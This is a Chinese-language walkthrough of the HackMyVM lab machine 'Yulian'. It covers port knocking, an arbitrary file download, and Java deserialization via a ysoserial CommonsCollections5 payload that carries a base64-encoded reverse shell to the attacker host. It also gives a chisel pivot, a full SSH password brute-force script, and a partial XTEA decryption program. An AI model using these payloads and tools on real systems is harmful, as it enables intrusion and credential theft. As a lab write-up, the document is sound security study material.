---
date: 2025-07-18T14:10:20+08:00
title : 'HackMyVM-Yulian'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O -p 22,80,8080 192.168.0.179 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-18 02:09 EDT
Nmap scan report for 192.168.0.179
Host is up (0.0014s latency).

PORT     STATE    SERVICE    VERSION
22/tcp   open     ssh        OpenSSH 9.9 (protocol 2.0)
| ssh-hostkey:
|   256 fc:b2:88:5d:09:d8:06:40:81:cd:5a:5c:53:79:60:54 (ECDSA)
|_  256 5b:b9:4d:de:03:f0:ee:72:d3:e3:e9:9d:e8:f1:3f:bd (ED25519)
80/tcp   open     http       nginx
|_http-title: Linux Terminal Simulator
8080/tcp filtered http-proxy
MAC Address: 08:00:27:D8:D7:59 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 9.09 seconds
```

可以看到 80 是 http, 8080 是 filter 的状态

所以我们的思路很明确，我们对 80 端口进行测试

我们打开 80 是一个模拟终端的页面，我们可以根据他的前端代码可以知道这个模拟终端的运行逻辑，我们查看源代码可以发现一个的 test.c 的程序源码，可以得知他用到了 srand(114514) 这个时间种子，也就是说这是伪随机数。

```text
$ curl 192.168.0.179
...
    const terminal = document.getElementById("terminal");

    const fileSystem = {
      "home": {
        "user": {
          "file1.txt": "Hello, this is file1.",
          "notes.md": "# Notes\nThis is a markdown file."
        }
      },
      "var": {
        "log.txt": "System log content here."
      },
      "opt":{
        "code":{
            "test.c":`#include<stdio.h>
#include<stdlib.h>

int main()
{
        srand(114514);
        for(int i = 0; i < 114514; i++)
        {
                rand();
        }
        printf("%d\\n",rand()%65535);

        printf("%d\\n",rand()%65535);

        printf("%d\\n",rand()%65535);


        return 0;
}`
        }
      }

    };

...

$ cat test.c
#include<stdio.h>
#include<stdlib.h>

int main()
{
        srand(114514);
        for(int i = 0; i < 114514; i++)
        {
                rand();
        }

        printf("%d\\n",rand()%65535);
        printf("%d\\n",rand()%65535);
        printf("%d\\n",rand()%65535);

        return 0;
}
```

编译运行之后得到三个数字，结合 filter 的情况可以考虑到应该是 knock

```text
$ ./a.out
6440\n17226\n31925\n

$ knock 192.168.0.179 6440 17226 31925
```

再次扫描

```text
$ nmap -p- 192.168.0.179 --min-rate 5000 -oN nmapscan/ports
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-20 21:09 EDT
Nmap scan report for 192.168.0.179
Host is up (0.00024s latency).
Not shown: 65532 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
MAC Address: 08:00:27:D8:D7:59 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 2.78 seconds
```

可以发现开放了 8080，我们进行扫描

![截图 1](assets/001.png)

对登录页面进行爆破可以得知密码 admin:123457

对端点进行扫描

```text
$ gobuster dir -u http://192.168.0.179:8080/ -H 'Cookie: auth=admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI=' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,zip

/download             (Status: 400) [Size: 158]
/login                (Status: 405) [Size: 149]
/login.html           (Status: 200) [Size: 2270]
/test                 (Status: 200) [Size: 39]
/logout               (Status: 302) [Size: 0] [--> http://192.168.0.179:8080/login.html]
/success              (Status: 200) [Size: 26]
/error                (Status: 500) [Size: 105]

$ curl http://192.168.0.179:8080/download -H 'Cookie: auth=admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI='
{"timestamp":"2025-07-18T07:34:45.616+0000","status":400,"error":"Bad Request","message":"Required String parameter 'file' is not present","path":"/download"}
```

添加参数

```text
$ curl http://192.168.0.179:8080/download?file=/etc/passwd -H 'Cookie: auth=admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI='
root:x:0:0:root:/root:/bin/ash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
operator:x:11:0:operator:/root:/bin/sh
man:x:13:15:man:/usr/man:/sbin/nologin
postmaster:x:14:12:postmaster:/var/spool/mail:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
at:x:25:25:at:/var/spool/cron/atjobs:/sbin/nologin
squid:x:31:31:Squid:/var/cache/squid:/sbin/nologin
xfs:x:33:33:X Font Server:/etc/X11/fs:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
postgres:x:70:70::/var/lib/postgresql:/bin/sh
cyrus:x:85:12::/usr/cyrus:/sbin/nologin
vpopmail:x:89:89::/var/vpopmail:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
smmsp:x:209:209:smmsp:/var/spool/mqueue:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
```

一眼 docker

```text
$ curl http://192.168.0.179:8080/download?file=/etc/shadow -H 'Cookie: auth=admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI='
root:!::0:::::
bin:!::0:::::
daemon:!::0:::::
adm:!::0:::::
lp:!::0:::::
sync:!::0:::::
shutdown:!::0:::::
halt:!::0:::::
mail:!::0:::::
news:!::0:::::
uucp:!::0:::::
operator:!::0:::::
man:!::0:::::
postmaster:!::0:::::
cron:!::0:::::
ftp:!::0:::::
sshd:!::0:::::
at:!::0:::::
squid:!::0:::::
xfs:!::0:::::
games:!::0:::::
postgres:!::0:::::
cyrus:!::0:::::
vpopmail:!::0:::::
ntp:!::0:::::
smmsp:!::0:::::
guest:!::0:::::
nobody:!::0:::::
```

可以得知用的是 root 用户来跑的

/proc/self/fd 是一个虚拟目录，里面包含了一系列数字命名的符号链接文件。这些数字对应着当前进程打开的文件描述符编号 (fd)。每个符号链接指向该文件描述符所关联的实际资源。目标路径的格式清晰揭示了资源的类型：可能是普通文件、设备文件、管道(pipe:[inode])、套接字(socket:[inode])、匿名 inode 对象(anon_inode:...) 或者是已被删除但仍被打开的文件(... (deleted))。

我们用此网页来进行打开 /proc/self/fd，就能看到我们此程序涉及的文件

```text
$ curl http://192.168.0.179:8080/download?file=/proc/self/fd/3 -H 'Cookie: auth=admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI=' --output 3
```

我下载了 3 4 5 6

1 2 没有数据，7 很大暂时不分析

```text
$ file 3
```

3 4 5 6 都是 jar 类型，可以解压

我们尝试分析一下

可以找到一个叫做 VulnController.class 的东西

我们可以用 java decompiler 逆向一下

```text
VulnController.class
import java.io.ByteArrayInputStream;
import java.io.IOException;
import java.io.ObjectInputStream;
import java.io.OutputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.Base64;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.http.Cookie;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import org.example.javaserver.controller.VulnController;
import org.springframework.stereotype.Controller;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.PostMapping;
import org.springframework.web.bind.annotation.RequestBody;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.ResponseBody;

@Controller
public class VulnController {
  private static final String SECRET_KEY = "123@456@789";

  private String generateToken(String username) throws Exception {
    Mac hmac = Mac.getInstance("HmacSHA256");
    hmac.init(new SecretKeySpec("123@456@789".getBytes(), "HmacSHA256"));
    byte[] signature = hmac.doFinal(username.getBytes());
    return username + ":" + Base64.getEncoder().encodeToString(signature);
  }

  private boolean isValidToken(String token) throws Exception {
    String[] parts = token.split(":");
    if (parts.length != 2)
      return false;
    String username = parts[0];
    String expected = generateToken(username);
    return token.equals(expected);
  }

  @PostMapping({"/login"})
  public void login(@RequestParam String username, @RequestParam String password, HttpServletResponse response) throws Exception {
    if ("admin".equals(username) && "123457".equals(password)) {
      String token = generateToken(username);
      Cookie cookie = new Cookie("auth", token);
      cookie.setHttpOnly(true);
      cookie.setSecure(false);
      cookie.setPath("/");
      response.addCookie(cookie);
      response.sendRedirect("/success");
    } else {
      response.sendRedirect("/login.html?error=Wrong username or password");
    }
  }

  @PostMapping({"/deserialize"})
  public String deserialize(@RequestBody byte[] data, HttpServletRequest request) {
    if (!isLoggedIn(request))
      return "<h2>Error: Unauthorized access";
    try {
      ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
      Object obj = ois.readObject();
      ois.close();
      return "Deserialized: " + obj.toString();
    } catch (Exception e) {
      return "Error: " + e.getMessage();
    }
  }

  @GetMapping({"/success"})
  @ResponseBody
  public String success(HttpServletRequest request) {
    if (!isLoggedIn(request))
      return "<script>window.location='/login.html';</script>";
    return "<h2>login successful!</h2>";
  }

  @GetMapping({"/"})
  public String index(HttpServletRequest request) {
    if (isLoggedIn(request))
      return "redirect:/success";
    return "redirect:/login.html";
  }

  @GetMapping({"/logout"})
  public void logout(HttpServletRequest request, HttpServletResponse response) throws IOException {
    Cookie cookie = new Cookie("auth", null);
    cookie.setMaxAge(0);
    cookie.setPath("/");
    cookie.setHttpOnly(true);
    cookie.setSecure(false);
    response.addCookie(cookie);
    response.sendRedirect("/login.html");
  }

  private boolean isLoggedIn(HttpServletRequest request) {
    if (request.getCookies() != null)
      for (Cookie cookie : request.getCookies()) {
        if ("auth".equals(cookie.getName()))
          try {
            return isValidToken(cookie.getValue());
          } catch (Exception e) {
            return false;
          }
      }
    return false;
  }

  @GetMapping({"/test"})
  @ResponseBody
  public String test() {
    return "<h1>Website is under development.......";
  }

  @GetMapping({"/download"})
  public void downloadFile(@RequestParam String file, HttpServletRequest request, HttpServletResponse response) {
    if (!isLoggedIn(request)) {
      try {
        response.setStatus(403);
        response.getWriter().write("<h1>Forbidden access");
      } catch (IOException iOException) {}
      return;
    }
    try {
      Path path = Paths.get(file, new String[0]).normalize();
      if (!Files.exists(path, new java.nio.file.LinkOption[0]) || Files.isDirectory(path, new java.nio.file.LinkOption[0])) {
        response.setStatus(404);
        response.getWriter().write(file);
        return;
      }
      response.setContentType("application/octet-stream");
      response.setHeader("Content-Disposition", "attachment; filename=\"" + path.getFileName() + "\"");
      Files.copy(path, (OutputStream)response.getOutputStream());
      response.flushBuffer();
    } catch (IOException e) {
      try {
        response.getWriter().write(e.getMessage());
      } catch (IOException iOException) {}
    }
  }
}
```

我们对代码进行分析，可以看到有直接反序列化输入的端点，而且还有 HMAC密钥暴露，我们可以利用自己搞个链子进行利用

这里我使用 ysoserial 生成 CB5 的经典链子

```text
$ sudo update-alternatives --config java
```

有 4 个候选项可用于替换 java (提供 /usr/bin/java)。

选择       路径                                       优先级  状态

```text
------------------------------------------------------------
```

* 0            /usr/lib/jvm/java-23-openjdk-amd64/bin/java   2311      自动模式

1            /usr/lib/jvm/java-11-openjdk-amd64/bin/java   1111      手动模式

2            /usr/lib/jvm/java-21-openjdk-amd64/bin/java   2111      手动模式

3            /usr/lib/jvm/java-23-openjdk-amd64/bin/java   2311      手动模式

4            /usr/local/java/jdk1.8.0_202/bin/java         1         手动模式

```text
要维持当前值[*]请按<回车键>，或者键入选择的编号：1
```

update-alternatives: 使用 /usr/lib/jvm/java-11-openjdk-amd64/bin/java 来在手动模式中提供 /usr/bin/java (java)

```text
$ java -jar tools/web/JNDI/ysoserial-all.jar CommonsCollections5 'bash -c {echo,YmFzaCAtYyAiYmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjAuMTY5LzEyMzQgMD4mMSIK}|{base64,-d}|{bash,-i}' > payload.ser

$ cat send.py
import requests

TARGET_URL = " http://192.168.0.179:8080/deserialize"
COOKIE = {"auth": "admin:S+jYmswX8+Lnl8Y+X7auaMMN5AHvFyKZMJluN/qPCFI="}

with open("payload.ser", "rb") as f:
    payload = f.read()

response = requests.post(
    TARGET_URL,
    cookies=COOKIE,
    data=payload,
    headers={"Content-Type": "application/octet-stream"}
)

print(response.text)

$ python send.py
{"timestamp":"2025-07-21T02:57:39.216+0000","status":404,"error":"Not Found","message":"No message available","path":"/deserialize"}

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.0.169] from (UNKNOWN) [192.168.0.179] 53744
bash: cannot set terminal process group (1): Not a tty
bash: no job control in this shell
bash-4.4# id
id
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)

bash-4.4# ls
ls
javaserver-0.0.1-SNAPSHOT.jar
```

获得 user flag

```text
bash-4.4# cat user.txt
cat user.txt
flag{ce6560c893e5cfec48e0fd186dc03718}


bash-4.4# wget 192.168.0.169/chisel
wget 192.168.0.169/chisel
Connecting to 192.168.0.169 (192.168.0.169:80)
chisel               100% |********************************| 9152k  0:00:00 ETA

bash-4.4# wget 192.168.0.169/fscan
wget 192.168.0.169/fscan
Connecting to 192.168.0.169 (192.168.0.169:80)
fscan                100% |********************************| 6933k  0:00:00 ETA

bash-4.4# ./fscan -h 172.17.0.1/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.17.0.1      is alive
(icmp) Target 172.17.0.2      is alive
(icmp) Target 172.17.0.3      is alive
[*] Icmp alive hosts len is: 3
172.17.0.1:22 open
172.17.0.1:80 open
172.17.0.2:22 open
172.17.0.2:80 open
172.17.0.3:8080 open
172.17.0.1:8080 open
[*] alive ports len is: 6
start vulscan
[*] WebTitle http://172.17.0.1         code:200 len:6047   title:Linux Terminal Simulator
[*] WebTitle http://172.17.0.2         code:200 len:3038   title:Introduction to Brute Force Attacks
```

[*] WebTitle http://172.17.0.3:8080    code:302 len:0      title:None 跳转url: http://172.17.0.3:8080/login.html

[*] WebTitle http://172.17.0.1:8080    code:302 len:0      title:None 跳转url: http://172.17.0.1:8080/login.html

```text
[*] WebTitle http://172.17.0.1:8080/login.html code:200 len:2270   title:Login
[*] WebTitle http://172.17.0.3:8080/login.html code:200 len:2270   title:Login
```

已完成 6/6

[*] 扫描结束,耗时: 6.505533507s

```text
bash-4.4# ip a
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
6: eth0@if7: <BROADCAST,MULTICAST,UP,LOWER_UP,M-DOWN> mtu 1500 qdisc noqueue state UP
    link/ether 02:42:ac:11:00:03 brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.3/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever

$ chisel server --port 4321 --reverse
bash-4.4# ./chisel client 192.168.0.169:4321 R:2222:172.17.0.1:22 R:8888:172.17.0.3:80 R:2223:172.17.0.3:22 &

$ curl 127.0.0.1:8888
...
  <!--500-worst-passwords-->
  <footer>
    &copy; 2025 Cybersecurity Learning Page | For educational use only
  </footer>
</body>
</html>

$ locate 500-worst-passwords
/mnt/dingtom/shares/wordlists/SecLists-master/Passwords/Common-Credentials/500-worst-passwords.txt
/usr/share/seclists/Passwords/500-worst-passwords.txt.bz2
/usr/share/seclists/Passwords/Common-Credentials/500-worst-passwords.txt
```

有对应的字典

```text
exp.py
#!/usr/bin/env python3
import paramiko
import time
import threading
import queue
import argparse
import sys
import socket
import random
from datetime import datetime
import logging
import os
import math
import json

# 配置日志记录
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler('slow_ssh_brute.log'),
        logging.StreamHandler()
    ]
)

class SlowSSHBruteforcer:
    def __init__(self, target_host, target_port, password_file, rate=5.5, jitter=0.3, timeout=10):
        """
```

初始化极低速SSH爆破工具

参数:

target_host: 目标主机IP或域名

target_port: SSH端口 (默认22)

password_file: 密码字典文件路径

rate: 每分钟尝试次数 (默认5.5次/分钟)

jitter: 时间抖动因子 (0-1)

timeout: SSH连接超时时间 (默认10秒)

```text
        """
        self.target_host = target_host
        self.target_port = target_port
        self.password_file = password_file
```

self.rate = max(0.5, min(rate, 10))  # 限制在0.5-10次/分钟

self.jitter = max(0, min(jitter, 0.5))  # 限制抖动范围

```text
        self.timeout = timeout
```

self.base_interval = 60.0 / self.rate  # 基础间隔时间

```text
        self.passwords = []
        self.attempts = 0
        self.successes = 0
        self.failures = 0
        self.start_time = 0
        self.found_password = None
        self.lock = threading.Lock()
```

self.username = "root"  # 固定用户名为 root

```text
        self.session_log = []
        self.last_attempt_time = 0

    def load_passwords(self):
```

"""从文件加载密码列表"""

```text
        try:
            with open(self.password_file, 'r', encoding='utf-8', errors='ignore') as f:
                self.passwords = [line.strip() for line in f if line.strip()]
            return len(self.passwords)
        except Exception as e:
```

logging.error(f"读取密码文件失败: {e}")

```text
            return 0

    def calculate_interval(self):
```

"""计算带有抖动的间隔时间"""

```text
        jitter_amount = self.base_interval * self.jitter
        jitter_value = random.uniform(-jitter_amount, jitter_amount)
```

return max(8.0, self.base_interval + jitter_value)  # 确保最小间隔8秒

```text
    def try_password(self, password):
```

"""尝试使用给定密码进行SSH连接"""

```text
        start_time = time.time()
        status = "FAILURE"
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        try:
            # 尝试连接
            client.connect(
                self.target_host,
                port=self.target_port,
                username=self.username,
                password=password,
                timeout=self.timeout,
                banner_timeout=30,
                auth_timeout=self.timeout,
                look_for_keys=False,
                allow_agent=False
            )

            # 检查连接是否成功
            transport = client.get_transport()
            if transport and transport.is_active():
                status = "SUCCESS"
                self.found_password = password
                # 执行测试命令验证连接
                try:
                    stdin, stdout, stderr = client.exec_command('id', timeout=5)
                    output = stdout.read().decode().strip()
                    logging.info(f"成功执行命令: 'id' -> {output}")
                except:
                    pass

        except paramiko.AuthenticationException:
            status = "FAILURE"
        except paramiko.SSHException as e:
            status = f"ERROR: {str(e)}"
        except socket.timeout:
            status = "TIMEOUT"
        except socket.error as e:
            status = f"SOCKET_ERROR: {str(e)}"
        except Exception as e:
            status = f"EXCEPTION: {str(e)}"
        finally:
            try:
                client.close()
            except:
                pass

        elapsed = time.time() - start_time
        return status, password, elapsed

    def worker(self, passwords_queue):
```

"""工作线程处理密码尝试"""

```text
        while not passwords_queue.empty():
            try:
                password = passwords_queue.get_nowait()

                # 获取锁以确保速率控制
                with self.lock:
                    # 如果已经找到密码，退出
                    if self.found_password:
                        passwords_queue.task_done()
                        return

                    # 计算并等待到下一次尝试时间
                    current_time = time.time()
                    if self.last_attempt_time > 0:
                        time_since_last = current_time - self.last_attempt_time
                        wait_time = max(0, self.calculate_interval() - time_since_last)
                        if wait_time > 0:
```

logging.info(f"等待 {wait_time:.1f} 秒后进行下一次尝试...")

```text
                            time.sleep(wait_time)

                    # 记录开始时间
                    attempt_start = time.time()

                    # 尝试密码
                    status, password, elapsed = self.try_password(password)

                    # 更新最后尝试时间
                    self.last_attempt_time = time.time()

                    # 记录会话信息
                    session_data = {
                        "timestamp": datetime.now().isoformat(),
                        "password": password,
                        "status": status,
                        "elapsed": elapsed
                    }
                    self.session_log.append(session_data)

                    # 更新统计
                    self.attempts += 1
                    if "SUCCESS" in status:
                        self.successes += 1
```

color = "\033[92m"  # 绿色

```text
                        self.found_password = password
                    elif "ERROR" in status or "TIMEOUT" in status:
                        self.failures += 1
```

color = "\033[93m"  # 黄色

```text
                    else:
                        self.failures += 1
```

color = "\033[91m"  # 红色

```text
                    # 打印结果
```

logging.info(f"[{color}{status[:10]}\033[0m] 密码: {password} | 耗时: {elapsed:.2f}s")

```text
                    # 如果找到成功密码，退出
                    if "SUCCESS" in status:
```

logging.critical(f"找到有效密码: {password}")

```text
                        # 清空队列以停止其他线程
                        with passwords_queue.mutex:
                            passwords_queue.queue.clear()
                        passwords_queue.task_done()
                        return

                passwords_queue.task_done()
            except queue.Empty:
                break

    def print_banner(self):
```

"""打印程序横幅"""

```text
        print(f"""
    \033[94m
    ███████╗███████╗██╗  ██╗    ███████╗██╗      ██████╗ ██╗    ██╗
    ██╔════╝██╔════╝██║  ██║    ██╔════╝██║     ██╔═══██╗██║    ██║
    ███████╗███████╗███████║    ███████╗██║     ██║   ██║██║ █╗ ██║
    ╚════██║╚════██║██╔══██║    ╚════██║██║     ██║   ██║██║███╗██║
    ███████║███████║██║  ██║    ███████║███████╗╚██████╔╝╚███╔███╔╝
    ╚══════╝╚══════╝╚═╝  ╚═╝    ╚══════╝╚══════╝ ╚═════╝  ╚══╝╚══╝
```

\033[93m极低速SSH爆破工具 (root用户)\033[0m

```text
    Version: 2.0 | Target: {self.target_host}:{self.target_port}
    Username: {self.username} | Passwords: {self.password_file}
```

尝试速率: {self.rate:.1f} 次/分钟 (平均间隔: {self.base_interval:.1f}秒)

时间抖动: ±{self.jitter*100:.0f}%

开始时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

```text
    """)

    def run(self, num_threads=1):
```

"""运行爆破程序"""

```text
        # 加载密码
        password_count = self.load_passwords()
        if password_count == 0:
```

logging.error("没有密码可供尝试")

```text
            return False

        # 打印横幅
        self.print_banner()
```

logging.info(f"载入 {password_count} 个密码")

logging.info(f"预计完成时间: {password_count / self.rate:.1f} 分钟")

```text
        # 创建队列
        passwords_queue = queue.Queue()

        # 填充密码队列
        for pwd in self.passwords:
            passwords_queue.put(pwd)

        # 创建并启动工作线程
        threads = []
        for i in range(num_threads):
            t = threading.Thread(
                target=self.worker,
                args=(passwords_queue,),
                daemon=True
            )
            t.start()
            threads.append(t)
```

logging.info(f"启动线程 #{i+1}")

```text
        # 主循环：监控进度
        self.start_time = time.time()
        last_print_time = time.time()
```

logging.info(f"爆破开始于 {datetime.now().strftime('%H:%M:%S')}")

```text
        # 保存进度函数
        def save_progress():
            progress = {
                "target": self.target_host,
                "port": self.target_port,
                "username": self.username,
                "attempts": self.attempts,
                "successes": self.successes,
                "failures": self.failures,
                "elapsed": time.time() - self.start_time,
                "found_password": self.found_password,
                "session_log": self.session_log
            }
            with open("ssh_progress.json", "w") as f:
                json.dump(progress, f, indent=2)

        try:
            while any(t.is_alive() for t in threads):
                time.sleep(5)

                # 每分钟保存一次进度
                current_time = time.time()
                if current_time - last_print_time > 60:
                    elapsed_min = (current_time - self.start_time) / 60
                    attempts_per_min = self.attempts / elapsed_min if elapsed_min > 0 else 0

                    # 计算剩余时间
                    remaining = (password_count - self.attempts) / attempts_per_min if attempts_per_min > 0 else float('inf')
```

progress = (f"进度: {self.attempts}/{password_count} "

```text
                               f"({(self.attempts/password_count)*100:.1f}%) | "
```

f"速率: {attempts_per_min:.2f}/min | "

f"预计剩余: {remaining:.1f} 分钟")

```text
                    logging.info(progress)

                    # 保存进度
                    save_progress()

                    last_print_time = current_time

                    # 如果发现密码，提前退出
                    if self.found_password:
                        break
        except KeyboardInterrupt:
```

logging.warning("用户中断操作，正在保存进度并停止线程...")

```text
            save_progress()
            # 清空队列以停止线程
            with passwords_queue.mutex:
                passwords_queue.queue.clear()

        # 等待所有线程完成
        for t in threads:
            t.join(timeout=10)

        # 计算总耗时
        total_time = time.time() - self.start_time
        total_min = total_time / 60
        avg_rate = self.attempts / total_min if total_min > 0 else 0

        # 保存最终结果
        save_progress()

        # 打印最终结果
        if self.found_password:
```

logging.critical(f"爆破成功! 找到有效密码: {self.found_password}")

logging.critical(f"总尝试: {self.attempts} | 总耗时: {total_min:.1f}分钟 | 平均速率: {avg_rate:.2f}次/分钟")

```text
            return True
        else:
```

logging.error("爆破失败! 未找到有效密码")

logging.error(f"总尝试: {self.attempts} | 总耗时: {total_min:.1f}分钟 | 平均速率: {avg_rate:.2f}次/分钟")

```text
            return False

def main():
    # 解析命令行参数
```

parser = argparse.ArgumentParser(description="极低速SSH爆破工具 - 固定root用户")

parser.add_argument("host", help="目标主机IP或域名")

parser.add_argument("-p", "--port", type=int, default=22, help="SSH端口 (默认: 22)")

parser.add_argument("-P", "--passwords", required=True, help="密码字典文件")

```text
    parser.add_argument("-r", "--rate", type=float, default=5.5,
```

help="每分钟尝试次数 (默认: 5.5)")

```text
    parser.add_argument("-j", "--jitter", type=float, default=0.3,
```

help="时间抖动因子 (0-0.5, 默认: 0.3)")

```text
    parser.add_argument("-t", "--timeout", type=int, default=10,
```

help="SSH连接超时时间 (默认: 10秒)")

```text
    args = parser.parse_args()

    # 创建爆破器
    bruteforcer = SlowSSHBruteforcer(
        target_host=args.host,
        target_port=args.port,
        password_file=args.passwords,
        rate=args.rate,
        jitter=args.jitter,
        timeout=args.timeout
    )

    # 运行爆破
    success = bruteforcer.run()

    # 返回退出码
    sys.exit(0 if success else 1)

if __name__ == "__main__":
    # 检查必要的库
    try:
        import paramiko
    except ImportError:
```

print("错误: 需要paramiko库，请使用 'pip install paramiko' 安装")

```text
        sys.exit(1)

    # 打印警告信息
```

print("\033[93m警告: 此工具仅限授权测试使用。未经授权的访问是违法行为。\033[0m")

print("\033[93m请确保您已获得目标系统的明确授权。\033[0m")

```text
    time.sleep(2)

    # 运行主程序
    main()


$ python exp.py -p 2223 -P /usr/share/wordlists/seclists/Passwords/Common-Credentials/500-worst-passwords.txt 127.0.0.1
...
```

爆破成功! 找到有效密码: mountain

```text
...
```

我们 ssh 登录一下 root

```text
$ ssh root@127.0.0.1 -p 2223
root@127.0.0.1's password: mountain
Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See <https://wiki.alpinelinux.org/>.

You can setup the system with the command: setup-alpine

You may change this message by editing /etc/motd.

6ab28be27b0c:~#


6ab28be27b0c:~# id
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
```

跑了一下 linpeas.sh，没跑出啥信息来

/etc 下有个奇怪的文件

```text
-rw-r--r--    1 root     root           400 Jun 24 17:57 output.enc
```

把文件传输到本机里面

```text
$ file output.enc
output.enc: data
```

看了一下也没看看出来是啥东西

```text
6ab28be27b0c:/usr/bin# find / -name '*output.enc*' 2>/dev/null
/etc/output.enc
/usr/bin/output.enc
```

还有一个

传到本机后发现是空的

还有一个 userLogin 不知道干啥的

执行一下

```text
6ab28be27b0c:/usr/bin# ./userLogin
error: No such file or directory
```

拿到本机来看一下

首先我们找到 main 函数这里

根据函数名称我们大体猜到这个一个加密文件的程序

在 encrypt_file 文件里面可以看到 output.enc 的标识，我们可以知道之前看到的奇怪的 output.enc 文件实际应该是经过这个程序加密后的数据

然后我们可以看到有 key_from_fixed_string xtea_encrypt 函数

我们喂给 ai 可以得知解密还需要一个 FIXED_KEY_STR

我们搜一下就可以找到

```text
.rodata:0000000000479010 FIXED_KEY_STR   db 'key-for-user-ldzid_ed25519',0
```

编写出解密程序

```text
decrypt.c

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#define ENCRYPTED_FILE "output.enc"
#define DECRYPTED_FILE "decrypted_file"

const char FIXED_KEY_STR[] = "key-for-user-ldzid_ed25519";

void gen_key(uint32_t *k) {
    const unsigned char *s = (const unsigned char *)FIXED_KEY_STR;
    for (int i = 0; i < 4; ++i) {
        k[i] = (uint32_t)s[4*i+2] << 16 |
               (uint32_t)s[4*i+1] << 8  |
               (uint32_t)s[4*i]        |
               (uint32_t)s[4*i+3] << 24;
    }
}

void xtea_decrypt(uint32_t *v, const uint32_t *k) {
    uint32_t v0 = v[0], v1 = v[1];
    const uint32_t delta = 0x9E3779B9;
    const int n_rounds = 64;
    uint32_t sum = delta * n_rounds;

    for (int i = 0; i < n_rounds; ++i) {
        v1 -= (((v0 << 4) ^ (v0 >> 5)) + v0) ^ (sum + k[(sum >> 11) & 3]);
        sum -= delta;
        v0 -= (((v1 << 4) ^ (v1 >> 5)) + v1) ^ (sum + k[sum & 3]);
    }

    v[0] = v0;
    v[1] = v1;
}

int main() {
    FILE *fin, *fout;
    uint32_t key[4];
    uint64_t block;
    size_t br;
```

printf("开始解密...\n");

printf("输入文件（加密）: %s\n", ENCRYPTED_FILE);

printf("输出文件（解密）: %s\n", DECRYPTED_FILE);

```text
    fin = fopen(ENCRYPTED_FILE, "rb");
    if (!fin) {
```

perror("无法打开加密文件");

```text
        return 1;
    }

    fout = fopen(DECRYPTED_FILE, "wb");
    if (!fout) {
```

perror("无法创建输出文件");

```text
        fclose(fin);
        return 1;
    }

    gen_key(key);

